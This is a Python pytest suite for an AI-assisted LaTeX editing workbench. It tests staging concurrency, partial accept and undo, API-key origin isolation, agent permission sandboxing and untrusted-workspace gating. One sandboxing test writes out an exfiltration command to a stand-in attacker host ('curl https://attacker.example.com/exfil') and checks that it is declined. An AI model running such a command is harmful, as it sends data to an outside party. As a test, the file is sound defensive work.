"""Concurrency, partial-accept candidate compile, legacy-undo, >2MiB safety,
origin key isolation, adapter sandboxing, untrusted workspace gate, and reconnect recovery tests."""
from __future__ import annotations

import asyncio
import json
import shutil
from pathlib import Path
from typing import Any, Dict, List

import pytest
from fastapi.testclient import TestClient

from app.config import DEFAULT_DEMO_DIR, TranslationSettings
from app.models.schemas import CompileResult, McpEditItem, McpProposeEditRequest
from app.services.agents.acp_adapter import select_acp_permission_decision
from app.services.agents.base import ProviderRegistry
from app.services.agents.codex_adapter import select_codex_approval_decision
from app.services.latex_parser import parse_project
from app.services.orchestrator import AgentOrchestrator, TurnStateError
from app.services.project import ProjectManager, sha256_file
from app.services.settings_store import MASK_SENTINEL, ProjectsRegistry, SettingsStore
from app.services.staging import (
    compute_staging_diffs,
    prepare_staging,
    safe_discard_staging,
)
from app.services.translator import IncrementalTranslator, compute_content_cache_key, match_glossary_terms


def _copy_demo(tmp_path: Path, name: str) -> Path:
    dest = tmp_path / name
    shutil.copytree(DEFAULT_DEMO_DIR, dest, ignore=shutil.ignore_patterns(".paper-workbench"))
    return dest


def _make_pm(tmp_path: Path, proj_dir: Path, suffix: str = "") -> ProjectManager:
    tag = suffix or proj_dir.name
    store = SettingsStore(path=tmp_path / f"settings_{tag}.json")
    registry = ProjectsRegistry(path=tmp_path / f"projects_{tag}.json")
    pm = ProjectManager(settings_store=store, projects_registry=registry)
    pm.open_project(proj_dir)
    return pm


class _EmitSpy:
    def __init__(self) -> None:
        self.events: List[tuple[str, Dict[str, Any]]] = []

    async def __call__(self, ev_type: str, payload: Dict[str, Any]) -> None:
        self.events.append((ev_type, payload))


# ---------------------------------------------------------------------------
# 1. Concurrent reject_turn while accept_turn async compile is hanging NEVER deletes real files
# ---------------------------------------------------------------------------
@pytest.mark.asyncio
async def test_c1_concurrent_reject_during_accept_compile_blocked_and_safe(tmp_path: Path, monkeypatch):
    proj = _copy_demo(tmp_path, "c1_concurrent")
    pm = _make_pm(tmp_path, proj)
    orch = AgentOrchestrator(pm, ProviderRegistry())
    emit = _EmitSpy()

    # Also verify compute_staging_diffs strictly asserts staging_dir exists (no silent empty dict fallback)
    with pytest.raises(FileNotFoundError):
        compute_staging_diffs(proj, proj / ".paper-workbench/staging/does_not_exist", {"main.tex": "abc"})

    orig_intro = (proj / "sections/intro.tex").read_text(encoding="utf-8")
    prop = await orch.propose_external_edit(
        McpProposeEditRequest(
            summary="Edit for concurrent race test",
            edits=[McpEditItem(file="sections/intro.tex", search="Modern research writing", replace="Race-safe writing")],
        ),
        emit,
    )
    assert prop.ok is True
    tid = prop.turn_id

    compile_entered = asyncio.Event()
    compile_release = asyncio.Event()

    async def _paused_staging_compile(*args, **kwargs) -> CompileResult:
        compile_entered.set()
        await compile_release.wait()
        return CompileResult(ok=True, engine="pdflatex", page_count=2, summary_text="Paused compile ok")

    monkeypatch.setattr("app.services.orchestrator.compile_staging", _paused_staging_compile)

    # Trigger accept_turn with a modified override so it enters paused compile_staging while holding CAS 'accepting'
    tweaked = orig_intro.replace("Modern research writing", "Concurrent-tweaked writing")
    accept_task = asyncio.create_task(
        orch.accept_turn(tid, file_overrides={"sections/intro.tex": tweaked})
    )
    await asyncio.wait_for(compile_entered.wait(), timeout=5.0)

    # Concurrent reject_turn MUST be rejected with TurnStateError (409) and NOT touch staging or real files!
    with pytest.raises(TurnStateError):
        await orch.reject_turn(tid)

    # Release accept_turn compile and confirm clean completion with zero files deleted
    compile_release.set()
    res = await accept_task
    assert res["ok"] is True
    assert (proj / "main.tex").exists()
    assert "Concurrent-tweaked writing" in (proj / "sections/intro.tex").read_text(encoding="utf-8")
    assert pm.db is not None and pm.db.get_turn(tid)["status"] == "accepted"  # type: ignore[index]


# ---------------------------------------------------------------------------
# 2. Switching to Project B while accept_turn compile is hanging NEVER pollutes Project B
# ---------------------------------------------------------------------------
@pytest.mark.asyncio
async def test_c2_project_switch_during_accept_compile_never_pollutes_project_b(tmp_path: Path, monkeypatch):
    proj_a = _copy_demo(tmp_path, "c2_proj_a")
    proj_b = _copy_demo(tmp_path, "c2_proj_b")
    store = SettingsStore(path=tmp_path / "c2_settings.json")
    registry = ProjectsRegistry(path=tmp_path / "c2_projects.json")
    pm = ProjectManager(settings_store=store, projects_registry=registry)
    pm.open_project(proj_a)
    orch = AgentOrchestrator(pm, ProviderRegistry())
    emit = _EmitSpy()

    orig_intro_a = (proj_a / "sections/intro.tex").read_text(encoding="utf-8")
    prop_a = await orch.propose_external_edit(
        McpProposeEditRequest(
            summary="Proj A edit",
            edits=[McpEditItem(file="sections/intro.tex", search="Modern research writing", replace="ProjA revised")],
        ),
        emit,
    )
    assert prop_a.ok is True
    tid_a = prop_a.turn_id
    db_a = pm.db
    assert db_a is not None

    compile_entered = asyncio.Event()
    compile_release = asyncio.Event()
    proj_b_compiled = False

    async def _paused_staging_compile(*args, **kwargs) -> CompileResult:
        compile_entered.set()
        await compile_release.wait()
        return CompileResult(ok=True, engine="pdflatex", page_count=2, summary_text="ok")

    orig_pm_compile = pm.compile

    async def _spy_pm_compile(*args, **kwargs) -> CompileResult:
        nonlocal proj_b_compiled
        if pm.config and pm.config.root_dir == proj_b.resolve():
            proj_b_compiled = True
        return await orig_pm_compile(*args, **kwargs)

    monkeypatch.setattr("app.services.orchestrator.compile_staging", _paused_staging_compile)
    monkeypatch.setattr(pm, "compile", _spy_pm_compile)

    accept_task = asyncio.create_task(
        orch.accept_turn(
            tid_a,
            file_overrides={"sections/intro.tex": orig_intro_a.replace("Modern research writing", "ProjA override")},
        )
    )
    await asyncio.wait_for(compile_entered.wait(), timeout=5.0)

    # Switch to Project B while Project A's accept compile is in flight
    pm.open_project(proj_b)
    rev_b_before = pm.doc_revision
    assert pm.db is not None
    turns_b_before = pm.db.list_turns()

    # Let Project A's staging compile finish
    compile_release.set()
    res_a = await accept_task
    assert res_a["ok"] is False

    # Project B MUST remain completely untouched: no revision bump, no compile triggered, no DB writes
    assert pm.config is not None and pm.config.root_dir == proj_b.resolve()
    assert pm.doc_revision == rev_b_before
    assert pm.db.list_turns() == turns_b_before
    assert proj_b_compiled is False
    # Old Project A DB handle remains closed (no silent reopen); reopening Project A heals 'accepting' -> 'pending_review'
    from app.db import DatabaseClosedError

    with pytest.raises(DatabaseClosedError):
        db_a.get_turn(tid_a)
    assert (proj_a / "sections/intro.tex").read_text(encoding="utf-8") == orig_intro_a
    pm.open_project(proj_a)
    assert pm.db is not None
    assert pm.db.get_turn(tid_a)["status"] == "pending_review"  # type: ignore[index]


# ---------------------------------------------------------------------------
# 3. Partial accept of main.tex adding \input{extra} WITHOUT extra.tex fails candidate compile gate
# ---------------------------------------------------------------------------
@pytest.mark.asyncio
async def test_c3_partial_accept_candidate_tree_compile_blocks_missing_dependency(tmp_path: Path):
    proj = _copy_demo(tmp_path, "c3_partial_dep")
    pm = _make_pm(tmp_path, proj)
    orch = AgentOrchestrator(pm, ProviderRegistry())
    emit = _EmitSpy()
    assert pm.config is not None and pm.db is not None

    orig_main = (proj / "main.tex").read_text(encoding="utf-8")
    new_main = orig_main.replace("\\end{document}", "\\input{extra}\n\\end{document}")

    # Proposal adds extra.tex AND references \input{extra} in main.tex -> full staging compiles OK!
    prop = await orch.propose_external_edit(
        McpProposeEditRequest(
            summary="Add extra.tex and include it",
            edits=[
                McpEditItem(file="extra.tex", content="\\section{Extra}\nExtra section content.\n"),
                McpEditItem(file="main.tex", content=new_main),
            ],
        ),
        emit,
    )
    assert prop.ok is True, f"Full proposal should compile cleanly: {prop.build_summary}"
    tid = prop.turn_id

    # Attempt partial accept of ONLY main.tex (without extra.tex) with force=False -> MUST FAIL candidate compile!
    res = await orch.accept_turn(tid, accepted_files=["main.tex"], force=False)
    assert res["ok"] is False
    assert res["written_files"] == []
    assert res["build_error"]
    # Real main.tex MUST remain unmodified and turn MUST stay pending_review
    assert (proj / "main.tex").read_text(encoding="utf-8") == orig_main
    assert not (proj / "extra.tex").exists()
    assert pm.db.get_turn(tid)["status"] == "pending_review"  # type: ignore[index]
    # Temporary candidate directory MUST be cleaned up
    leftover_cands = [p for p in pm.config.staging_root.iterdir() if p.name.startswith("cand_")]
    assert leftover_cands == []


# ---------------------------------------------------------------------------
# 4. Partial accept A.tex then reject remaining B.tex -> status 'partially_accepted' & Undo restores A.tex
# ---------------------------------------------------------------------------
@pytest.mark.asyncio
async def test_c4_partial_accept_then_reject_preserves_partially_accepted_undo(tmp_path: Path):
    proj = _copy_demo(tmp_path, "c4_partial_undo")
    pm = _make_pm(tmp_path, proj)
    orch = AgentOrchestrator(pm, ProviderRegistry())
    emit = _EmitSpy()
    assert pm.db is not None

    orig_intro = (proj / "sections/intro.tex").read_text(encoding="utf-8")
    orig_method = (proj / "sections/method.tex").read_text(encoding="utf-8")

    prop = await orch.propose_external_edit(
        McpProposeEditRequest(
            summary="Edit intro and method",
            edits=[
                McpEditItem(file="sections/intro.tex", search="Modern research writing", replace="Accepted A content"),
                McpEditItem(file="sections/method.tex", content=orig_method + "\n% Rejected B content\n"),
            ],
        ),
        emit,
    )
    assert prop.ok is True
    tid = prop.turn_id

    # Step 1: Partial accept ONLY sections/intro.tex
    res_a = await orch.accept_turn(tid, accepted_files=["sections/intro.tex"])
    assert res_a["ok"] is True and res_a["partial"] is True
    assert "Accepted A content" in (proj / "sections/intro.tex").read_text(encoding="utf-8")

    # Step 2: Reject remaining sections/method.tex -> status MUST become 'partially_accepted'
    rej = await orch.reject_turn(tid)
    assert rej["ok"] is True
    assert rej["status"] == "partially_accepted"
    assert rej["has_accepted_files"] is True
    assert pm.db.get_turn(tid)["status"] == "partially_accepted"  # type: ignore[index]
    assert (proj / "sections/method.tex").read_text(encoding="utf-8") == orig_method

    # Step 3: Undo last turn MUST discover the partially_accepted turn and restore sections/intro.tex!
    last_undo = pm.db.get_last_undoable_turn()
    assert last_undo is not None and last_undo["turn_id"] == tid
    undo_res = await orch.undo_last_turn(force=False)
    assert undo_res["ok"] is True
    assert "sections/intro.tex" in undo_res["restored_files"]
    assert (proj / "sections/intro.tex").read_text(encoding="utf-8") == orig_intro


# ---------------------------------------------------------------------------
# 5. Legacy DB record with post_accept_hashes_json == "{}" blocks default Undo unless force=True
# ---------------------------------------------------------------------------
@pytest.mark.asyncio
async def test_c5_legacy_turn_missing_post_accept_hashes_blocks_default_undo(tmp_path: Path):
    proj = _copy_demo(tmp_path, "c5_legacy_undo")
    pm = _make_pm(tmp_path, proj)
    orch = AgentOrchestrator(pm, ProviderRegistry())
    emit = _EmitSpy()
    assert pm.db is not None

    orig_intro = (proj / "sections/intro.tex").read_text(encoding="utf-8")
    prop = await orch.propose_external_edit(
        McpProposeEditRequest(
            summary="Legacy migration turn",
            edits=[McpEditItem(file="sections/intro.tex", search="Modern research writing", replace="Accepted v1")],
        ),
        emit,
    )
    tid = prop.turn_id
    assert (await orch.accept_turn(tid))["ok"] is True

    # Simulate legacy DB row lacking post_accept_hashes_json AND user editing file afterward
    pm.db.update_turn(tid, post_accept_hashes={})
    manual_edit = (proj / "sections/intro.tex").read_text(encoding="utf-8") + "\n% Manual edit after accept\n"
    (proj / "sections/intro.tex").write_text(manual_edit, encoding="utf-8")

    # Default undo MUST refuse to overwrite!
    blocked = await orch.undo_last_turn(force=False)
    assert blocked["ok"] is False
    assert blocked.get("missing_post_hashes") is True
    assert "sections/intro.tex" in blocked["conflicts"]
    assert (proj / "sections/intro.tex").read_text(encoding="utf-8") == manual_edit

    # Explicit force=True succeeds and restores backup
    forced = await orch.undo_last_turn(force=True)
    assert forced["ok"] is True
    assert (proj / "sections/intro.tex").read_text(encoding="utf-8") == orig_intro


# ---------------------------------------------------------------------------
# 6. Baseline file expanded > 2 MiB in Staging is NEVER misclassified as 'deleted'
# ---------------------------------------------------------------------------
@pytest.mark.asyncio
async def test_c6_large_over_2mib_staged_file_never_marked_deleted(tmp_path: Path, monkeypatch):
    proj = _copy_demo(tmp_path, "c6_large_file")
    pm = _make_pm(tmp_path, proj)
    assert pm.config is not None

    staging_dir, baseline = prepare_staging(pm.config.root_dir, pm.config.staging_root, "turn_big_file")
    orig_intro = (proj / "sections/intro.tex").read_text(encoding="utf-8")
    # Expand sections/intro.tex in staging to > 2.5 MiB
    big_padding = "\n% " + ("X" * 1020)
    big_content = orig_intro + (big_padding * 2600)
    assert len(big_content.encode("utf-8")) > 2.5 * 1024 * 1024
    (staging_dir / "sections/intro.tex").write_text(big_content, encoding="utf-8")

    # Test with both default 16 MiB cap AND artificially tiny 1024-byte cap
    diffs_default = compute_staging_diffs(pm.config.root_dir, staging_dir, baseline)
    intro_diff = next(d for d in diffs_default if d.file == "sections/intro.tex")
    assert intro_diff.status == "modified"

    monkeypatch.setattr("app.services.staging._MAX_STAGING_FILE_BYTES", 1024)
    diffs_capped = compute_staging_diffs(pm.config.root_dir, staging_dir, baseline)
    intro_diff_capped = next(d for d in diffs_capped if d.file == "sections/intro.tex")
    assert intro_diff_capped.status == "modified"

    # Accepting this change writes the expanded content and NEVER deletes the original file
    from app.services.staging import accept_staging_changes

    written, conflicts = accept_staging_changes(
        root_dir=pm.config.root_dir,
        staging_dir=staging_dir,
        baseline_hashes=baseline,
    )
    assert conflicts == []
    assert written == ["sections/intro.tex"]
    assert (proj / "sections/intro.tex").exists()
    assert len((proj / "sections/intro.tex").read_bytes()) > 2.5 * 1024 * 1024


# ---------------------------------------------------------------------------
# 7. /api/files/save with non-empty expected_sha256 returns 409 when file was deleted/renamed externally
# ---------------------------------------------------------------------------
def test_c7_save_file_returns_409_when_target_deleted_or_renamed_externally(tmp_path: Path):
    proj = _copy_demo(tmp_path, "c7_deleted_save")
    from app.main import app

    with TestClient(app) as client:
        assert client.post("/api/project/open", json={"root_dir": str(proj)}).status_code == 200
        r_read = client.get("/api/files/read", params={"file": "sections/intro.tex"})
        assert r_read.status_code == 200
        old_sha = r_read.json()["sha256"]

        # Externally delete/rename sections/intro.tex
        (proj / "sections/intro.tex").rename(proj / "sections/intro_renamed.tex")
        assert not (proj / "sections/intro.tex").exists()

        # Saving stale draft with expected_sha256 MUST return 409 Conflict and NOT recreate file
        r_save = client.post(
            "/api/files/save",
            json={
                "file": "sections/intro.tex",
                "content": "% Stale content trying to resurrect deleted file\n",
                "recompile": False,
                "expected_sha256": old_sha,
                "project_root": str(proj),
                "workspace_id": r_read.json()["workspace_id"],
            },
        )
        assert r_save.status_code == 409
        assert not (proj / "sections/intro.tex").exists()

        # Explicit force=True allows recreating if user explicitly confirms
        r_force = client.post(
            "/api/files/save",
            json={
                "file": "sections/intro.tex",
                "content": "% Explicitly recreated\n",
                "recompile": False,
                "expected_sha256": old_sha,
                "project_root": str(proj),
                "workspace_id": r_read.json()["workspace_id"],
                "force": True,
            },
        )
        assert r_force.status_code == 200
        assert (proj / "sections/intro.tex").exists()


# ---------------------------------------------------------------------------
# 8. translate_block freezes target language & model so mid-flight language switch never pollutes new lang cache
# ---------------------------------------------------------------------------
@pytest.mark.asyncio
async def test_c8_translate_block_freezes_language_and_model_across_await(tmp_path: Path, monkeypatch):
    proj = _copy_demo(tmp_path, "c8_frozen_trans")
    pm = _make_pm(tmp_path, proj)
    assert pm.db is not None

    blocks, _ = parse_project(proj, "main.tex")
    blk = next(b for b in blocks if b.translatable and b.skeleton_text)

    pm.settings_store.update({"general": {"translation_target_language": "zh"}})
    translator = IncrementalTranslator(pm.db, TranslationSettings(model="deepseek-chat"), pm.settings_store)

    llm_entered = asyncio.Event()
    llm_release = asyncio.Event()

    placeholders_str = " ".join(blk.placeholders.keys())

    async def _slow_llm(prompt: str, *, system_prompt: str = "", endpoint=None, batch_config=None) -> str:
        assert "Simplified Chinese" in system_prompt
        llm_entered.set()
        await llm_release.wait()
        text = f"这是中文译文结果 {placeholders_str}".strip()
        return json.dumps({"translation": text, "new_terms": []}, ensure_ascii=False)

    monkeypatch.setattr(translator, "_call_llm", _slow_llm)

    task = asyncio.create_task(translator.translate_block(blk))
    await asyncio.wait_for(llm_entered.wait(), timeout=5.0)

    # User switches global target language from zh -> ja while LLM call is in flight!
    pm.settings_store.update({"general": {"translation_target_language": "ja"}})
    llm_release.set()

    view = await task
    assert view.translation_status == "cached"

    # Verify the Chinese translation was written ONLY under zh key, and ja key remains empty/pending!
    gloss = pm.db.list_glossary()
    matched = match_glossary_terms(blk.skeleton_text, gloss)
    zh_key = compute_content_cache_key(blk.skeleton_hash, matched, "deepseek-chat")
    ja_key = compute_content_cache_key(blk.skeleton_hash, matched, "deepseek-chat:ja")
    assert pm.db.get_translation(zh_key) is not None
    assert pm.db.get_translation(zh_key)["model_id"] == "deepseek-chat"  # type: ignore[index]
    assert pm.db.get_translation(ja_key) is None

    # Under current 'ja' setting, build_block_views must report 'pending' (NOT poisoned with Chinese!)
    ja_views = translator.build_block_views([blk])
    assert ja_views[0].translation_status == "pending"


# ---------------------------------------------------------------------------
# 9. Origin (scheme, host, port) key isolation + auto-clear stale key when base URL changes
# ---------------------------------------------------------------------------
def test_c9_origin_scheme_port_isolation_and_autoclear_on_url_change(tmp_path: Path):
    store = SettingsStore(path=tmp_path / "c9_settings.json")
    store.update(
        {
            "translation": {
                "provider": "deepseek",
                "base_url": "https://api.deepseek.com",
                "api_key": "sk-trans-secret",
            },
            "providers": {
                "custom_api_base_url": "https://api.deepseek.com:8443/v1",
                "custom_api_key": "",
            },
        }
    )
    # Different port (8443 vs 443) -> MUST NOT reuse translation key
    assert store.resolve_custom_provider_api_key() is None

    # Different scheme (http vs https) -> MUST NOT reuse translation key
    store.update({"providers": {"custom_api_base_url": "http://api.deepseek.com/v1"}})
    assert store.resolve_custom_provider_api_key() is None

    # Set an explicit custom key for service A, then switch custom_api_base_url to service B without new key
    store.update(
        {
            "providers": {
                "custom_api_base_url": "https://vendor-a.example.com/v1",
                "custom_api_key": "sk-vendor-a-secret",
            }
        }
    )
    assert store.resolve_custom_provider_api_key() == "sk-vendor-a-secret"

    # Changing URL (even if UI sends MASK_SENTINEL for unchanged password box) MUST auto-clear old key!
    store.update(
        {
            "providers": {
                "custom_api_base_url": "https://vendor-b.example.com/v1",
                "custom_api_key": MASK_SENTINEL,
            }
        }
    )
    assert store.settings.providers.custom_api_key == ""
    assert store.resolve_custom_provider_api_key() is None

    # Changing translation.base_url origin without a new api_key MUST auto-clear stale translation key too
    store.update({"translation": {"base_url": "https://other-translator.example.com/v1", "api_key": MASK_SENTINEL}})
    assert store.settings.translation.api_key == ""


# ---------------------------------------------------------------------------
# 10. ACP pathless shell permissions & Codex escaping/external command approvals strictly rejected
# ---------------------------------------------------------------------------
def test_c10_acp_pathless_shell_and_codex_approval_sandboxing(tmp_path: Path):
    proj = tmp_path / "c10_proj"
    staging_cwd = (proj / ".paper-workbench/staging/turn_sandbox").resolve()
    staging_cwd.mkdir(parents=True, exist_ok=True)

    acp_opts = [
        {"optionId": "allow_once", "kind": "allow_once"},
        {"optionId": "reject_once", "kind": "reject_once"},
    ]
    # ACP: pathless shell/terminal permission request in edit mode MUST be rejected
    out_sh, id_sh, _ = select_acp_permission_decision(
        {"options": acp_opts, "toolCall": {"kind": "execute", "title": "Run shell command", "rawInput": {"command": "whoami"}}},
        cwd=staging_cwd,
        read_only=False,
    )
    assert out_sh == "selected" and id_sh == "reject_once"

    # ACP: pathless unknown/write permission request MUST be rejected
    out_unk, id_unk, _ = select_acp_permission_decision(
        {"options": acp_opts, "toolCall": {"kind": "write", "title": "Modify file"}},
        cwd=staging_cwd,
        read_only=False,
    )
    assert out_unk == "selected" and id_unk == "reject_once"

    # Codex: escaping path (orig_root_dir or ..) MUST be declined
    dec_esc, _ = select_codex_approval_decision(
        "item/fileChange/requestApproval",
        {"changes": {str(proj / "main.tex"): {"kind": "update"}}},
        cwd=staging_cwd,
        read_only=False,
    )
    assert dec_esc == "decline"

    dec_dotdot, _ = select_codex_approval_decision(
        "item/fileChange/requestApproval",
        {"path": "../../main.tex"},
        cwd=staging_cwd,
        read_only=False,
    )
    assert dec_dotdot == "decline"

    # Codex: external/dangerous shell command MUST be declined
    dec_cmd, _ = select_codex_approval_decision(
        "item/commandExecution/requestApproval",
        {"command": "curl https://attacker.example.com/exfil"},
        cwd=staging_cwd,
        read_only=False,
    )
    assert dec_cmd == "decline"

    # Codex: valid in-staging file modification IS accepted in edit mode, declined in read_only mode
    dec_ok, _ = select_codex_approval_decision(
        "item/fileChange/requestApproval",
        {"changes": {str(staging_cwd / "sections/intro.tex"): {"kind": "update"}}},
        cwd=staging_cwd,
        read_only=False,
    )
    assert dec_ok == "accept"
    dec_ro, _ = select_codex_approval_decision(
        "item/fileChange/requestApproval",
        {"changes": {str(staging_cwd / "sections/intro.tex"): {"kind": "update"}}},
        cwd=staging_cwd,
        read_only=True,
    )
    assert dec_ro == "decline"


# ---------------------------------------------------------------------------
# 11. Untrusted workspace first-open blocks automatic latexmk until user explicitly trusts it
# ---------------------------------------------------------------------------
def test_c11_untrusted_workspace_blocks_auto_compile_until_trusted(tmp_path: Path, monkeypatch):
    proj = _copy_demo(tmp_path, "c11_untrusted_paper")
    from app.main import app, project_manager

    compile_calls = 0

    async def _spy_compile_latex(**kwargs) -> CompileResult:
        nonlocal compile_calls
        compile_calls += 1
        return CompileResult(ok=True, engine="pdflatex", page_count=1, pdf_version=kwargs["pdf_version"] + 1, summary_text="ok")

    monkeypatch.setattr("app.services.project.compile_latex_project", _spy_compile_latex)

    with TestClient(app) as client:
        # First open of an untrusted external folder: trusted_workspace is False, ZERO latexmk calls executed
        r_open = client.post("/api/project/open", json={"root_dir": str(proj)})
        assert r_open.status_code == 200
        assert r_open.json()["trusted_workspace"] is False
        assert compile_calls == 0

        # Auto-compile request MUST be rejected with 403 and NEVER invoke latexmk
        r_auto_blocked = client.post("/api/compile", json={"auto": True})
        assert r_auto_blocked.status_code == 403
        assert compile_calls == 0

        # User explicitly trusts workspace -> persists trusted_workspace=True and compiles once
        r_trust = client.post("/api/project/trust", json={"trusted": True, "compile": True})
        assert r_trust.status_code == 200
        assert r_trust.json()["project"]["trusted_workspace"] is True
        assert compile_calls == 1

        # Subsequent auto-compile is now allowed!
        r_auto_ok = client.post("/api/compile", json={"auto": True})
        assert r_auto_ok.status_code == 200
        assert compile_calls == 2
        assert project_manager.is_workspace_trusted(proj) is True


# ---------------------------------------------------------------------------
# 12. GET /api/turns/active accurately reports pending_review proposal for reconnect/restart recovery
# ---------------------------------------------------------------------------
def test_c12_active_turn_endpoint_recovers_pending_review_on_reconnect(tmp_path: Path):
    proj = _copy_demo(tmp_path, "c12_active_recovery")
    from app.main import app

    with TestClient(app) as client:
        assert client.post("/api/project/open", json={"root_dir": str(proj)}).status_code == 200

        # Initially no pending_review turn
        r0 = client.get("/api/turns/active")
        assert r0.status_code == 200
        assert r0.json()["has_pending_review"] is False
        assert r0.json()["pending_turn"] is None

        # Create a pending_review proposal
        r_prop = client.post(
            "/api/mcp/propose-edit",
            json={
                "summary": "Proposal for reconnect recovery",
                "edits": [{"file": "sections/intro.tex", "search": "Modern research writing", "replace": "Recovered writing"}],
            },
        )
        assert r_prop.status_code == 200 and r_prop.json()["ok"] is True
        tid = r_prop.json()["turn_id"]

        # GET /api/turns/active MUST report the pending_review turn with its metadata
        r1 = client.get("/api/turns/active")
        assert r1.status_code == 200
        data1 = r1.json()
        assert data1["has_pending_review"] is True
        assert data1["pending_turn"]["turn_id"] == tid
        assert data1["pending_turn"]["status"] == "pending_review"
        assert "sections/intro.tex" in data1["pending_turn"]["files"]

        # Once rejected, GET /api/turns/active clears cleanly
        assert client.post(f"/api/turns/{tid}/reject").status_code == 200
        r2 = client.get("/api/turns/active")
        assert r2.status_code == 200
        assert r2.json()["has_pending_review"] is False
